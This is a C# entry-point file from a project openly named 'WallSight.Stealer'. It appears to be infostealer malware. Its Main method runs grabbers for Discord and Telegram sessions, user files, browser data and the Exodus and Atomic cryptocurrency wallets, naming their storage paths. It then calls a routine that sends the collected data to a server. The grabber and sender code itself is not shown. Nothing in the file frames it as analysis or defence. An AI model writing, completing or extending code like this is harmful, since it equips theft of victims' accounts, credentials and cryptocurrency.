using WallSight.Stealer.Core;
using WallSight.Stealer.Core.Browsers;
using WallSight.Stealer.Network;

namespace WallSight.Stealer
{
    public class Program
    {
        static async Task Main()
        {
            await Task.WhenAll(
                Task.Run(() => DiscordGrabber.Extract()),
                Task.Run(() => TelegramGrabber.Extract()),
                Task.Run(() => FileGrabber.Extract()),
                Task.Run(() => BrowserDataProcessor.Execute()),
                Task.Run(() => CryptoGrabber.Extract("Exodus", @"Exodus\exodus.wallet")),
                Task.Run(() => CryptoGrabber.Extract("Atomic", @"atomic\Local Storage\leveldb"))
            );

            await Sender.SendToServer();
            Console.ReadLine();
        }
    }
}
